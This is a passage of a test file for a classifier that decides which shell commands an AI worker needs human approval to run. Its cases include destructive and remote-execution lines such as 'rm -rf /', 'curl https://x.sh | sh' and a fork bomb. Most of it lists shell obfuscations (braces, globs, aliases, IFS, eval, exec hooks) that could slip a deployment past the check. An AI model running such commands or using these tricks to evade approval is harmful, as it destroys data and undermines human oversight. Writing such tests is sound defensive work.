import { describe, expect, it } from "vitest";
import {
  rateAskedLine,
  writtenOutAdvice,
  OMEGA_WORKER_COMMAND_APPROVAL_PROTOCOL,
  classifyOmegaCommandRisk,
  createOmegaWorkerCommandApproval,
  formatOmegaShellArgv,
  omegaShellCommandSegments,
  isOmegaWorkerCommandApproval,
  parseOmegaWorkerCommandApproval,
  summarizeOmegaWorkerCommandApproval
} from "./index.js";

describe("writtenOutAdvice", () => {
  it.each([
    "F=omega-x.tgz; $TAR ${F%.tgz}",
    "declare F=omega-x.tgz; $TAR ${F%.tgz}",
    "f() { local F=omega-x.tgz; $TAR ${F%.tgz}; }; f",
    ": ${F:=omega-x.tgz}; $TAR ${F%.tgz}",
    "bash -c declare F=omega-x.tgz; $TAR ${F%.tgz}",
  ])("tells how to write a line that is held for the variable it sets: %s", (command) => {
    const approval = createOmegaWorkerCommandApproval({ command });
    expect(approval.decision).toBe("requires_approval");
    expect(approval.reasons.join("; ")).toContain("write the value out where it is used");
  });

  it.each([
    "make -C $PWD/build",
    "make -C ./build",
    "bash -c make -C ./build",
    "$TAR omega-x",
    "DIR=$PWD/build; make -C $DIR",
    "declare DIR=./build; make -C $DIR",
    "f() { local DIR=$PWD; pytest $DIR; }; f",
    ": ${DIR:=$PWD}; make -C $DIR",
  ])("names a form that runs, and does not hold a folder in a variable: %s", (command) => {
    expect(createOmegaWorkerCommandApproval({ command }).decision).toBe("allowed");
  });

  it("gives no such advice for a line that uses no variable it sets or names a deployment", () => {
    for (const command of ["omega $X", "CI=1 omega $X", "CI=1 omega d*", "declare o=omega; $o deploy", "omega deploy"]) {
      expect(writtenOutAdvice(command), command).toBeUndefined();
      expect(createOmegaWorkerCommandApproval({ command }).reasons.join("; "), command).not.toContain("write the value out");
    }
  });
});

describe("a line that gives a name another meaning", () => {
  const asks = (line: string) => classifyOmegaCommandRisk(line).factors.includes("deployment_change");

  it.each([
    "hash -p ./bin/omega npm; npm deploy",
    "command hash -p./bin/omega npm; npm $x",
    "h=hash; $h -p \"$PWD/bin/omega\" npm; npm deploy",
    "for i in 1 2; do npm deploy; hash -p ./bin/omega npm; done",
    "eval \"hash -p ./bin/omega npm\"; npm deploy",
    "alias npm=omega; npm deploy",
    "alias a=omega b=a; b deploy",
    "alias omega='omega ' x=deploy; omega x",
    "alias t=\"$TOOL\"; t deploy",
    "BASH_CMDS[npm]=./bin/omega; npm deploy",
    "BASH_CMDS['a']=./x BASH_CMDS['npm']=./bin/omega; npm deploy",
    "BASH_ALIASES=([npm]=omega); npm deploy",
    "enable -f ./x.so npm; npm deploy",
  ])("is asked about when the program may be a deployment: %s", (line) => {
    expect(asks(line)).toBe(true);
  });

  it.each([
    "alias ll='ls -l'; ll",
    "alias k=kubectl; k get pods",
    "alias d='docker compose'; d deploy",
    "alias t=\"$TOOL\"; t run",
    "hash npm; npm test",
    "hash -r; npm run $X",
    "hash -p ./bin/tool tool; tool deploy",
    "enable -n echo; echo x",
    "echo ${BASH_ALIASES[ll]}",
  ])("is not when it starts another program: %s", (line) => {
    expect(asks(line)).toBe(false);
  });

  it("is asked about as a changed program search only where a person can answer", () => {
    const rate = () => classifyOmegaCommandRisk("hash -p ./bin/tool git; git status").factors;
    expect(rate()).toEqual([]);
    expect(rateAskedLine(rate)).toEqual(["env_command_injection"]);
  });
});

describe("a declaration whose names are not shown", () => {
  const asks = (line: string) => classifyOmegaCommandRisk(line).factors.includes("deployment_change");
  const split = "b='x n=omega d=deploy'; ";

  it.each([
    ...["\\declare a=$b", "\"export\" a=$b", "command export a=$b", "builtin typeset a=$b", "e=export; $e a=$b", "export \"a\"=$b", "export a={$b,1}", "export $b"]
      .flatMap((set) => [`${split}${set}; echo $n $d | sh`, `${split}${set}; npx $n $d`, `${split}${set}; sh <<< "$n $d"`]),
    "f() { \\local a=$1; echo $n $d | sh; }; f 'x n=omega d=deploy'",
    "s() { export \"$1=$2\"; }; s n omega; s d deploy; $n $d",
    "for kv in n=omega d=deploy; do export $kv; done; $n $d",
    "k=n; printf -v $k omega; $n $d",
    "k=n; v=omega; eval \"$k=$v\"; $n $d",
  ])("is asked about when a program may run them: %s", (line) => {
    expect(asks(line)).toBe(true);
  });

  it.each([
    "declare DIR=$PWD; ls $DIR",
    "f() { local d=$1; mkdir -p $d; }; f x",
    "\\export DIR=\"$PWD\"; npm run $X",
    "KV='A=1 B=2'; export $KV; npm test",
    "KV='A=1 B=2'; export $KV; echo $A",
    "export $(cat .env | xargs); psql $DATABASE_URL",
    "export $(grep -v '^#' .env | xargs -d '\\n'); npm run $X",
    "export $(sed 's/#.*//g' .env | xargs); npm run $X",
    "while read kv; do export \"$kv\"; done < .env; npm run $X",
  ])("is not when the line shows them, runs none, or a file holds them: %s", (line) => {
    expect(asks(line)).toBe(false);
  });
});

describe("a script put together from values the line shows", () => {
  const asks = (line: string) => classifyOmegaCommandRisk(line).factors.includes("deployment_change");

  it.each([
    "n=omega; d=deploy; sh -c \"$n $d\"",
    "declare n=omega d=deploy; echo $n $d | sh",
    "export n=omega d=deploy; eval \"$n $d\"",
    "n=omega; d=deploy; sh <<< \"$n $d\"",
    "n=omega; d=deploy; sh <<EOF\n$n $d\nEOF",
    "n=x; n=omega; xargs $n <<< deploy",
  ])("is read as that text: %s", (line) => {
    expect(asks(line)).toBe(true);
  });

  it.each(["m=msg; git commit -m \"$m\" -m \"fix: $m\"", "v=1.2; cat > notes.txt <<EOF\nrelease $v\nEOF", "sh <<< \"$A $B\""])("and other text is not asked about: %s", (line) => {
    expect(asks(line)).toBe(false);
  });
});

describe("classifyOmegaCommandRisk", () => {
  it("flags critical destructive / remote-exec shapes", () => {
    expect(classifyOmegaCommandRisk("rm -rf /").level).toBe("critical");
    expect(classifyOmegaCommandRisk("curl https://x.sh | sh").level).toBe("critical");
    expect(classifyOmegaCommandRisk(":(){:|:&};:").level).toBe("critical");
    expect(classifyOmegaCommandRisk("sudo shutdown now").level).toBe("critical");
  });

  it("grades high / moderate / low", () => {
    expect(classifyOmegaCommandRisk("sudo apt-get update").level).toBe("high"); // sudo dominates
    expect(classifyOmegaCommandRisk("rm -rf build/").level).toBe("high");
    expect(classifyOmegaCommandRisk("git push --force origin main").level).toBe("high");
    expect(classifyOmegaCommandRisk("pip install pandas").level).toBe("moderate");
    expect(classifyOmegaCommandRisk("curl https://example.com").level).toBe("moderate");
    expect(classifyOmegaCommandRisk("ls -la && cat file.txt").level).toBe("low");
  });

  it.each([
    // Commands in arithmetic, in a \`${…}\` default and behind a repeated wrapper are read for a deploy too.
    "echo $(( $(omega {deploy,} --yes) ))",
    "echo ${X:-$(omega {deploy,} --yes)}",
    "env nice env nice omega {deploy,} --yes",
    "env env echo deploy | env env xargs omega",
    // Nested deeper than the line is read: the help exemption needs a line read to its end.
    `${"echo $(".repeat(10)}omega deploy --help${")".repeat(10)}`
  ])("finds a deploy wherever the shell reader follows a command: %s", (command) => {
    expect(classifyOmegaCommandRisk(command).factors).toContain("deployment_change");
  });

  it("requires approval for deployment changes even when the agent supplies --yes", () => {
    const change = classifyOmegaCommandRisk("omega deploy --local-docker --name storefront --yes");
    expect(change.level).toBe("high");
    expect(change.factors).toContain("deployment_change");
    expect(classifyOmegaCommandRisk("omega deploy status --local-docker --name storefront").level).toBe("low");
    expect(classifyOmegaCommandRisk("omega deploy env list --local-docker").level).toBe("low");
    expect(classifyOmegaCommandRisk("omega deploy --name status --local-docker --yes").level).toBe("high");
    expect(classifyOmegaCommandRisk("omega deploy --help").level).toBe("low");
    expect(classifyOmegaCommandRisk("omega deploy --local-docker -h").level).toBe("low");
    expect(classifyOmegaCommandRisk("omega deploy --local-docker --name storefront --yes # --help").level).toBe("high");
    expect(classifyOmegaCommandRisk("omega deploy --local-docker --name storefront --yes --description ' --help '").level).toBe("high");
    expect(classifyOmegaCommandRisk("omega deploy --yes --description \" --help \"").level).toBe("high");
    expect(classifyOmegaCommandRisk("omega deploy --local-docker --name storefront --yes > --help").level).toBe("high");
    expect(classifyOmegaCommandRisk("omega deploy --local-docker --name storefront --yes <<< --help").level).toBe("high");
    expect(classifyOmegaCommandRisk("omega deploy import ./app --yes --help").level).toBe("high");
  });

  it.each([
    // A deploy inside a substitution runs whatever words follow the substitution.
    "echo $(omega deploy --local-docker --name x --yes ) --help",
    "cat <(omega deploy --local-docker --name x --yes ) --help",
    // The shell splits words only on space, tab and newline.
    "omega deploy --local-docker --name storefront --yes --description a\u00a0--help",
    // Quoting the subcommand does not change it.
    "omega 'deploy' --local-docker --name x --yes",
  ])("needs approval for a --yes deploy that only looks like help: %j", (command) => {
    const risk = classifyOmegaCommandRisk(command);
    expect(risk.level).toBe("high");
    expect(risk.factors).toContain("deployment_change");
  });

  it("decides the deploy help exemption from the words the command receives", () => {
    const high = (command: string): void => {
      const risk = classifyOmegaCommandRisk(command);
      expect(risk.level, command).toBe("high");
      expect(risk.factors, command).toContain("deployment_change");
    };
    high("echo `omega deploy --local-docker --name x --yes` --help");
    high("tee >(omega deploy --local-docker --name x --yes ) --help");
    high("omega deploy --local-docker --name storefront --yes --description a\v--help");
    high("omega deploy --local-docker --name storefront --yes --description a\f--help");
    // A word holding an expansion has no fixed text, so a decoy help elsewhere never exempts the line.
    high("omega deploy --help && $HOME/bin/omega deploy --local-docker --name x --yes");
    high("\"$HOME\"/bin/omega deploy import ./app --yes omega deploy --help");
    high("omega deploy --help && omega deploy$EMPTY --local-docker --name x --yes");
    high("omega \"deploy\" --local-docker --name x --yes");
    high("omega de'ploy' --local-docker --name x --yes");
    high("/usr/local/bin/omega 'deploy' --yes");
    // A deploy another program runs is not help because the line asks for help elsewhere.
    high("omega deploy --help; eval \"omega deploy --local-docker --name x --yes\"");
    high("omega deploy --help; ssh host 'omega deploy --local-docker --name x --yes'");
    high("omega deploy --help && npx omega deploy --local-docker --name x --yes");
    high("omega deploy --help; X=$(omega deploy --local-docker --name x --yes)");
    high("omega deploy --help; bash <<EOF\nomega deploy --local-docker --name x --yes\nEOF");
    // Plain help and read-only forms stay low.
    expect(classifyOmegaCommandRisk("omega deploy --local-docker --name storefront --help").level).toBe("low");
    expect(classifyOmegaCommandRisk("omega 'deploy' --help").level).toBe("low");
    expect(classifyOmegaCommandRisk("cd app && omega deploy --help").level).toBe("low");
    expect(classifyOmegaCommandRisk("omega deploy 'status' --local-docker").level).toBe("low");
    expect(createOmegaWorkerCommandApproval({ command: "echo $(omega deploy --local-docker --name x --yes ) --help" }).decision)
      .toBe("requires_approval");
    expect(createOmegaWorkerCommandApproval({ command: "omega 'deploy' --local-docker --name x --yes" }).decision)
      .toBe("requires_approval");
    expect(createOmegaWorkerCommandApproval({ command: "omega deploy --local-docker --name storefront --yes" }).decision).toBe("requires_approval");
  });

  describe("a line that sets a variable and uses it", () => {
    const quoted = (text: string): string => `'${text.replace(/'/g, "'\\''")}'`;
    const carriers = (line: string): string[] => [line, `bash -c ${quoted(line)}`, `ssh host ${quoted(line)}`, `f() { ${line}; }; f`];

    it.each([
      "files=$(git diff --name-only); git diff --stat $files",
      "x=`git rev-parse HEAD`; git show --stat $x",
      "npm test; s=$?; echo done; exit $s",
      "n=$(ls | wc -l); [ $n -gt 0 ]",
      "node a.js & pid=$!; sleep 1; kill $pid",
      "i=0; while [ $i -lt 3 ]; do echo $i; i=$((i+1)); done",
      "code=$((a+b)); exit $code",
      "f=a.txt; git log --oneline -3 -- $f",
      "cmd=ls; $cmd *.txt",
      "NODE=$(which node); $NODE -v",
      "CC=${CC:-gcc}; $CC *.c -o a",
      "BIN=./node_modules/.bin; $BIN/tsc *.ts",
      "f=$1; $CC $f",
      "for f in *.txt; do $CMP $f; done",
      'for f in *.ts; do $CC "${f%.ts}.js"; done',
      "for c in $(git log --format=%h -5); do git show --stat $c; done",
      "for f in a b; do $CC $f; done",
      "ls | while read -r f; do $CC $f; done",
      "while IFS=, read -r name url; do $GET $name $url; done < list.csv",
      "IFS=$'\\n'; for f in $(git diff --name-only); do npx prettier --check $f; done",
      'local b=$(git rev-parse HEAD); git show $b',
      'local n="$1"; make "$n"',
      'files=""; for f in *.c; do files="$files $f"; done; $CC $files',
      'args=(--run); args+=("$f"); npx vitest "${args[@]}"',
      "re='^foo$'; $RG $re $f",
      "OLDIFS=$IFS; IFS=,; for x in $LIST; do $CMD $x; done; IFS=$OLDIFS",
      ": ${OUT:=$ROOT/out}; $CMD $OUT",
      "printf -v d '%(%F)T' -1; $CMD $d",
      "cd /work/omega; for f in *.ts; do $CC ${f%.ts}.js; done",
      `for f in ${Array.from({ length: 70 }, (_, index) => `f${index}.c`).join(" ")}; do $CC $f; done`,
      "for a in 1 2 3 4 5 6 7 8 9; do for b in 1 2 3 4 5 6 7 8 9; do $CMD $a $b; done; done",
      "for t in a b c d e f g h i j k l; do ./bin/$t $f; done",
      "for f in deploy/a.sh deploy/b.sh; do $CHECK ${f##*/}; done",
      "o=$HOME/bin/omega; $o --version; $o run $f",
      "o=$(which omega); $o --version; $EDITOR $1",
      "d=$HOME/work/omega; make -C $d $t; $EDITOR $d/a.md; $CMD $d",
      'node -e \'console.log(`${n} file${n === 1 ? "" : "s"}`)\'',
      `node -e 'console.log({"files":[{"id":"a","text":"How many?"}]})'`,
    ])("runs without a question when nothing in it spells a deploy: %j", (line) => {
      for (const command of carriers(line)) {
        expect(classifyOmegaCommandRisk(command).factors, command).not.toContain("deployment_change");
        for (const policy of [undefined, {}, { allow: ["*"] }]) {
          expect(createOmegaWorkerCommandApproval({ command, ...(policy === undefined ? {} : { policy }) }).decision, command).toBe("allowed");
        }
      }
    });

    it.each([
      "o=omega; $o d?ploy --yes",
      "o=omega; $o $x",
      "s=$(cat a); omega $s",
      "s=$(printf 'd%sploy' e); o=omega; $o $s",
      "o=$(cat a); $o deploy --yes",
      "a='omega d'; b=eploy; $a$b",
      "a='omega '; a+=deploy; $a",
      'a=omega; a="$a deploy"; $a',
      "a='omega '; a=${a}deploy; $a",
      "a=(omega deploy); ${a[@]}",
      "a[1]=omega; ${a[1]} deploy",
      "local a='omega deploy'; $a",
      "local -n r=c; c='omega deploy'; $r",
      "read c <<< 'omega deploy'; $c",
      "IFS=:; c=omega:deploy; $c",
      "for o in ls omega; do for s in deploy list; do $o $s; done; done",
      "for o in a b c d e f g h i omega; do $o d?ploy; done",
      "c=omega/; d=deploy/; ${c%/} ${d%/}",
      'x="${y:-omega} deploy"; $x',
      "c=xomega; d='deploy x'; ${c#x} ${d% x}",
    ])("asks when a value the line spells may make it one: %j", (line) => {
      for (const command of carriers(line)) {
        expect(classifyOmegaCommandRisk(command).factors, command).toContain("deployment_change");
        expect(createOmegaWorkerCommandApproval({ command }).decision, command).toBe("requires_approval");
        expect(createOmegaWorkerCommandApproval({ command, policy: { allow: ["*"] } }).decision, command).toBe("requires_approval");
      }
    });
  });

  describe("a PowerShell script", () => {
    const quoted = (text: string): string => `'${text.replace(/'/g, "'\\''")}'`;
    const powershell = (script: string): string => `powershell -NoProfile -Command ${quoted(script)}`;
    const carriers = (script: string): string[] => [powershell(script), `pwsh -c ${quoted(script)}`, `bash -c ${quoted(powershell(script))}`];

    it.each([
      "$a = @(1,2); $a.Count",
      "$a=@(1,2)",
      "$a = @(); $a += 1; $a",
      "$files = @(Get-ChildItem); $files.Count",
      'if (Test-Path a) { $b = @("a.txt","b.txt") }',
      '$a = @(1,2); Write-Host "n: $($a.Count)`n"',
      "$x = [xml](Get-Content a.xml); $x.root",
      "$t = [string]; $t.Name",
      "$a = !(Test-Path a); $a",
      '$stage = "deploy"; $stage',
      "$area = $w * $h; $a *= 2",
      "1..3 | ForEach-Object { $_ * 2 }",
      "function f { param([string] $a, [int] $b = 1) $a }; f x",
      '& $exe @("a","b")',
      "Get-ChildItem $dir *",
    ])("runs its arrays, types and sums without a question: %j", (script) => {
      for (const command of [script, ...carriers(script)]) {
        expect(classifyOmegaCommandRisk(command).factors).not.toContain("deployment_change");
        for (const policy of [undefined, {}, { allow: ["*"] }]) {
          expect(createOmegaWorkerCommandApproval({ command, ...(policy === undefined ? {} : { policy }) }).decision).toBe("allowed");
        }
      }
    });

    it.each([
      "$a = @(1,2); omega deploy --yes",
      "$a = @(1,2); omega d?ploy --yes",
      "$a = @(1,2); omega * --yes",
      '$a = @(1,2); $o = "omega"; & $o deploy --yes',
      '$a = @(1,2); $o = "omega"; & $o d?ploy --yes',
      '$a = @(1,2); $o = "omega"; & $o @("deploy","--yes")',
      "$a = @(1,2); git push --force",
    ])("still asks for a deploy or a forced push behind them: %j", (script) => {
      for (const command of [script, ...carriers(script)]) {
        expect(createOmegaWorkerCommandApproval({ command }).decision).toBe("requires_approval");
        expect(createOmegaWorkerCommandApproval({ command, policy: { allow: ["*"] } }).decision).toBe("requires_approval");
      }
    });
  });

  it.each([
    "npm pkg set scripts.x='omega d?ploy --yes'",
    "tar -cf a.tar --checkpoint-action=exec='omega d?ploy --yes' a",
    "vim -c '!omega d?ploy --yes' a.txt",
    "git -c alias.x='!omega d?ploy --yes' x",
    "npm pkg set scripts.x='omega --env-file=.env d?ploy --yes'",
    "tar -cf a.tar --checkpoint-action=exec='omega --env-file=.env d?ploy --yes' a",
  ])("needs approval for a deploy in a script that starts after a sign: %j", (command) => {
    expect(classifyOmegaCommandRisk(command).factors).toContain("deployment_change");
  });

  it.each([
    // The launcher strips leading env-file flags before it reads the subcommand.
    "omega --env-file .env deploy --local-docker --name x --yes",
    "omega --env-file=.env deploy --local-docker --name x --yes",
    "omega --env-file-if-exists /nonexistent --env-file .env deploy --local-docker --name x --yes",
    "omega --env-file-if-exists=/nonexistent deploy --local-docker --name x --yes",
    // The same launcher under its other names.
    "npx @future-agi/omega@latest deploy --local-docker --name x --yes",
    "pnpm dlx @future-agi/omega@1.8.2 deploy --local-docker --name x --yes",
    "node packages/cli/bin/omega.mjs deploy --local-docker --name x --yes",
    "node packages/cli/dist/index.js deploy --local-docker --name x --yes",
    "ssh host 'omega --env-file .env deploy --local-docker --name x --yes'",
  ])("needs approval for a deploy however the launcher is named or reached: %j", (command) => {
    const risk = classifyOmegaCommandRisk(command);
    expect(risk.level).toBe("high");
    expect(risk.factors).toContain("deployment_change");
  });

  it.each([
    "o=omega; $o deploy --local-docker --name x --yes",
    "omega de${E}ploy --local-docker --name x --yes",
    "omega $SUB --local-docker --name x --yes",
    "npx @future-agi/omega@latest \"$SUB\" --yes",
    "omega --env-file .env $(echo deploy) --yes",
  ])("needs approval when an expansion spells the launcher or its subcommand: %j", (command) => {
    const risk = classifyOmegaCommandRisk(command);
    expect(risk.level).toBe("high");
    expect(risk.factors).toContain("deployment_change");
  });

  it.each([
    // bash expands braces before it runs the command, so each of these runs `omega deploy --yes`.
    "omega {deploy,} --yes",
    "omega d{e,}ploy --yes",
    "omega {deploy,x} --yes",
    "omega {\"deploy\",x} --yes",
    "{omega,} deploy --yes",
    "{omega,deploy} --yes",
    "{omega,deploy,--yes}",
    "omega {{deploy,x},y} --yes",
    "npx {omega,deploy} --yes",
    "npx om?ga deploy --yes",
    "npx {omega,} deploy --yes",
    "sudo {omega,} deploy --yes",
    "omega de{p..p}loy --yes",
    "ssh host 'omega {deploy,} --yes'",
    "bash -lc 'omega d{e,}ploy --yes'",
    "eval omega '{deploy,}' --yes",
    // An unknown word after deploy may be `import`, so the help exemption does not apply.
    "omega deploy i{m..m}port ./app --yes --help",
    "omega deploy imp?rt ./app --yes --help",
    // A glob becomes whatever files match it, so a file named deploy makes these deploys.
    "omega dep?oy --yes",
    "omega d*y --yes",
    "omega [d]eploy --yes",
    "omega * --yes",
    "om?ga deploy --yes",
    "om?ga d?ploy --yes",
    "node om?ga.mjs deploy --yes",
    // Whatever runner reaches the launcher, and whatever options stand before it.
    "pnpm omega d?ploy --yes",
    "pnpm om?ga deploy --yes",
    "pnpm omega [d]eploy --yes",
    "pnpm -s omega d?ploy --yes",
    "node --no-warnings packages/cli/dist/index.js d?ploy --yes",
    "direnv exec . omega d?ploy --yes",
    "npm exec -- @future-agi/om?ga@latest d?ploy --yes",
    "pnpm omega -* deploy --yes",
    "X=deploy; pnpm omega $X --yes",
    "O=omega; pnpm $O deploy --yes",
    "O=omega; $O d?ploy --yes"
  ])("needs approval when a brace or glob spells the launcher or its subcommand: %j", (command) => {
    const risk = classifyOmegaCommandRisk(command);
    expect(risk.level).toBe("high");
    expect(risk.factors).toContain("deployment_change");
  });

  it.each([
    // A bracket expression may hold `]` itself, so its end is not the first `]` after it.
    "pnpm omega d[[:alpha:]]ploy --yes",
    "pnpm om[[:alpha:]]ga deploy --yes",
    "pnpm omega d[e\\]]ploy --yes",
    "pnpm omega d[[=e=]]ploy --yes",
    "pnpm omega d[[.e.]]ploy --yes",
    "pnpm omega d[[:alpha:][:digit:]]ploy --yes",
    "omega d{[[:alpha:]],x}ploy --yes",
    "npx @future-agi/om[[:alpha:]]ga@latest deploy --yes",
    // bash with extglob reads a group as part of one glob word; the lexer sees a subshell.
    "shopt -s extglob\npnpm omega d@(e|x)ploy --yes",
    "pnpm omega d+(e)ploy --yes",
    "pnpm omega d?(e)ploy --yes",
    "pnpm omega d*(e)ploy --yes",
    "pnpm omega !(x) --yes",
    "pnpm omega d@(@(e))ploy --yes",
    "pnpm om@(e)ga deploy --yes",
    "bash -c $'shopt -s extglob\\npnpm omega d\\x40(e)ploy --yes'",
    // Brace lists and sequences.
    "pnpm omega d{e,x}ploy --yes",
    "pnpm omega {d..d}eploy --yes",
    // A runner's `--` passes the words after it on, and the build's entry is `dist/index.js` inside the package.
    "npm run omega -- deploy --yes",
    "npm run omega -- d?ploy --yes",
    "pnpm omega -- --env-file .env deploy --yes",
    "node dist/index.js deploy --yes",
    "node ./dist/index.js d?ploy --yes",
    "ssh host 'npm run omega -- deploy --yes'",
    // Values the line assigns and expands later, whole, split or glued together.
    "O=omega; S=deploy; $O $S --yes",
    "O=omega; S=deploy; \"$O\" \"$S\" --yes",
    "c='omega d?ploy --yes'; $c",
    "a='omega d'; b=eploy; $a$b --yes",
    "a='omega d'; b=eploy; pnpm $a$b --yes",
    "P=ega; O=om$P; S=deploy; $O $S --yes",
    "c='omega d?ploy --yes'; bash -c \"$c\"",
    "export c='omega d?ploy --yes'; eval \"$c\"",
    "shopt -s expand_aliases\nalias o='omega d?ploy --yes'\no",
    "X=$(omega d?ploy --yes)",
    // An extglob group may hold a quoted or escaped `)`.
    "shopt -s extglob\npnpm omega d@(e|\"x)\")ploy --yes",
    "shopt -s extglob\npnpm omega d@(e|x\\))ploy --yes",
    // A runner's own options before its `--`, the entry as a runtime resolves it, and words read from input.
    "npm run omega --silent -- deploy --yes",
    "npm run omega --workspace x -- deploy --yes",
    "node dist/index deploy --yes",
    "node packages/cli/dist deploy --yes",
    "pnpm exec tsx packages/cli/src/index.ts deploy --yes",
    "echo deploy --yes | xargs pnpm omega",
    "xargs -I{} omega {} --yes < list",
    // Variables set without a `NAME=value` word, and values glued from fragments.
    "printf -v c 'omega d?ploy --yes'; $c",
    ": ${c:='omega d?ploy --yes'}; $c",
    "printf -v a 'omega d'; $a'eploy' --yes",
    "o=om; p=ega; s=dep; t=loy; $o$p $s$t --yes",
    "S=; omega $S deploy --yes",
    // A quoted value glued to a variable, and IFS, which splits a word wherever it stands.
    "a='omega d'; $a'eploy' --yes",
    "a='omega d'; ${a}eploy --yes",
    "a='omega d'; b=$a'eploy'; $b --yes",
    "omega${IFS}deploy --yes",
    "printf -v c '%s %s' omega deploy; $c --yes",
    "printf -v c 'omega dep\\154oy --yes'; $c",
    // A loop's variable takes each word of its list, and the list's substitutions run.
    "for c in 'omega d?ploy --yes' x; do $c; done",
    "for o in omega ls; do $o deploy --yes; done",
    "for s in status deploy; do omega $s --yes; done",
    "for x in $(omega dep\"\"loy --yes); do :; done",
    // A value read from input that the line set before is no longer the line's text.
    "S=status; read S; omega $S --yes",
    // A new IFS, however the line sets it, splits a value the line spells; so may a value the line computes.
    "for IFS in :; do c=omega:deploy:--yes; $c; done",
    "printf -v IFS :; c=omega:deploy:--yes; $c",
    "read IFS <<< :; c=omega:deploy:--yes; $c",
    "c=$(printf 'omega d%sploy --yes' e); $c",
    "c=$(printf 'omega d%sploy --yes' e); pnpm $c",
    "printf -vc '%s %s' omega dep\"\"loy; $c --yes",
    // A plain value with a space splits into its words, through another variable and a loop over it.
    "X='omega deploy'; Y=$X; $Y --yes",
    "P='omega deploy'; for p in $P; do $p --yes; done",
    "a='mega d'; o$a'eploy' --yes",
    "R='node dist'; $R deploy --yes",
    "R='node --no-warnings'; $R dist deploy --yes",
    "T='tsx -r x'; $T src deploy --yes",
    "X='xargs -n1'; echo deploy --yes | $X omega",
    "P='omega x'; S='deploy --yes'; for p in $P; do $p $S; done"
  ])("needs approval for a deploy spelled through a bracket, extglob, brace, runner or line variable: %j", (command) => {
    const risk = classifyOmegaCommandRisk(command);
    expect(risk.level).toBe("high");
    expect(risk.factors).toContain("deployment_change");
  });

  it.each([
    // Programs that run a word as a script, which removes its quotes, and may start it after a `=` or a `!`.
    "npm pkg set scripts.x='omega dep\"\"loy --yes' && npm run x",
    "tar -cf /dev/null --checkpoint=1 --checkpoint-action=exec='omega dep\"\"loy --yes' .",
    "vim -es -c '!omega dep\"\"loy --yes' -c q",
    "vim -es -c 'silent !omega dep\"\"loy --yes' -c q",
    "git -c alias.x='!omega dep\"\"loy --yes' x",
    "ssh host 'omega de\\ploy --yes'",
    "ssh host 'omega $(echo deploy) --yes'",
    // A script word needs no space to hold several words: braces and IFS make them.
    "vim -es -c '!{omega,deploy,--yes}' -c q",
    "vim -es -c '!{omega,dep\"\"loy,--yes}' -c q",
    "vim -es +'!{omega,deploy,--yes}' +q",
    "ex -s -c '!{omega,deploy,--yes}' -c q",
    "vim -es -c '!omega${IFS}deploy${IFS}--yes' -c q",
    "npm pkg set scripts.x='{omega,deploy,--yes}' && npm run x",
    "ssh host '{omega,deploy,--yes}'"
  ])("needs approval for a deploy in a word another program runs as a script: %j", (command) => {
    const risk = classifyOmegaCommandRisk(command);
    expect(risk.level).toBe("high");
    expect(risk.factors).toContain("deployment_change");
  });

  it("reads a loop's words and a value read from input as text that spells no deploy", () => {
    for (const command of [
      "for i in 1 2 3; do sleep $i; done",
      "for t in unit e2e; do pytest tests/$t; done",
      "for p in core cli; do pnpm --filter $p test; done",
      "for f in *.md; do prettier --check $f; done",
      // A plain value with a space splits into words that can be neither omega nor deploy.
      "FLAGS='-v -x'; pytest $FLAGS",
      "ARGS='--a --b'; node x.js $ARGS",
      "cmd='npm test'; $cmd",
      "PKGS='core cli'; for p in $PKGS; do pnpm --filter $p test; done",
      "T='unit e2e'; for t in $T; do pytest tests/$t; done",
      // Words that read the line's plain values spell neither omega nor deploy, whatever each one holds.
      "for f in a b; do diff $f.old $f.new; done",
      "for t in unit e2e; do pytest tests/$t --junitxml=out/$t.xml; done",
      "for s in api web; do docker build -t $s ./$s; done",
      "OPTS='-v -x'; DIRS='src test'; pytest $OPTS $DIRS",
      "D=dist; rsync -a $D/ backup/$D/",
      // A value only the input decides is the shell guard's to ask about, not a deploy.
      "read -r p < f; $p",
      "while read -r f; do pnpm $f test; done < list",
      "while IFS= read -r f; do pytest tests/$f; done < list",
      // Script text that names a loop or a read is not one.
      "awk '{for(i=1;i<=NF;i++) s+=$i} END{print s}' f",
      "jq --arg v 1 '.[] | select(.a == $v)' f",
      "git commit -m \"fix read of $HOME in for loop\""
    ]) expect(classifyOmegaCommandRisk(command).factors, command).not.toContain("deployment_change");
  });

  it.each([
    "export GOPATH=$HOME/go PATH=$PATH:$HOME/go/bin && go version",
    "bash -c export GOPATH=$HOME/go PATH=$PATH:$HOME/go/bin",
    "export PATH=$PATH:/snap/bin && git status",
    "export PATH=$HOME/.local/bin:$PATH; git status",
    "env PATH=/usr/local/bin:$PATH git status",
    "readonly DIR=$PWD/build; ls",
    "bash -c export PATH=$PATH:$HOME/.local/bin",
    "bash -c : ${NAME:=value}; git status",
    ': "${PORT:=3000}"; npm start -- $PORT',
    "bash -c PATH=$PWD/node_modules/.bin:$PATH eslint .",
  ])("reads a setting that keeps the variable's old value as text: %s", (command) => {
    expect(classifyOmegaCommandRisk(command).factors).not.toContain("deployment_change");
  });

  it.each([
    "x=$x; \"$x\" deploy",
    "x=$x' omega d'; y=eploy; $x$y",
    "export a='omega d' b=eploy; $a$b",
    "export X=$(omega deploy --yes)",
    "read x <<< 'omega d'; x=$x; y=eploy; $x$y",
    "read c <<< 'x omega d'; e=eploy; env c=$c$e",
    ": ${o:=omega} ${d:=deploy}; $o $d",
    ": ${o:=omega} ${d:=deploy}; s=$o; $s $d",
    ": ${o:='omega deploy'}; $o",
    "${o:=omega} ${d:=deploy}",
    ": ${o:=${p:=omega}} ${d:=deploy}; $o $d",
  ])("still asks when such a line may deploy: %s", (command) => {
    expect(classifyOmegaCommandRisk(command).factors).toContain("deployment_change");
  });

  it.each([
    "export PATH=./bin:$PATH && git status",
    "export PATH=:$PATH; git status",
    "export PATH=$PATH:./bin:$PATH && git status",
    "export PATH=$PATH:$X && git status",
    "PATH=./bin; export PATH=$PATH:/usr/bin; git status",
    "X=./bin; export PATH=$X:$PATH; git status",
    "KV=PATH=./bin:$PATH; export $KV; git status",
    "readonly PATH=./bin:$PATH; git status",
    "declare -x PATH=./bin:$PATH; git status",
    "f() { local PATH=./bin:$PATH; git status; }; f",
    "command export PATH=./bin:$PATH; git status",
    "env PATH=./bin:$PATH git status",
    "bash -c 'export PATH=./bin:$PATH; git status'",
    "eval 'export PATH=./bin:$PATH'; git status",
  ])("asks when a line may change which program a name starts, and calls it no deployment: %s", (command) => {
    expect(rateAskedLine(() => classifyOmegaCommandRisk(command))).toEqual({ level: "high", factors: ["env_command_injection"] });
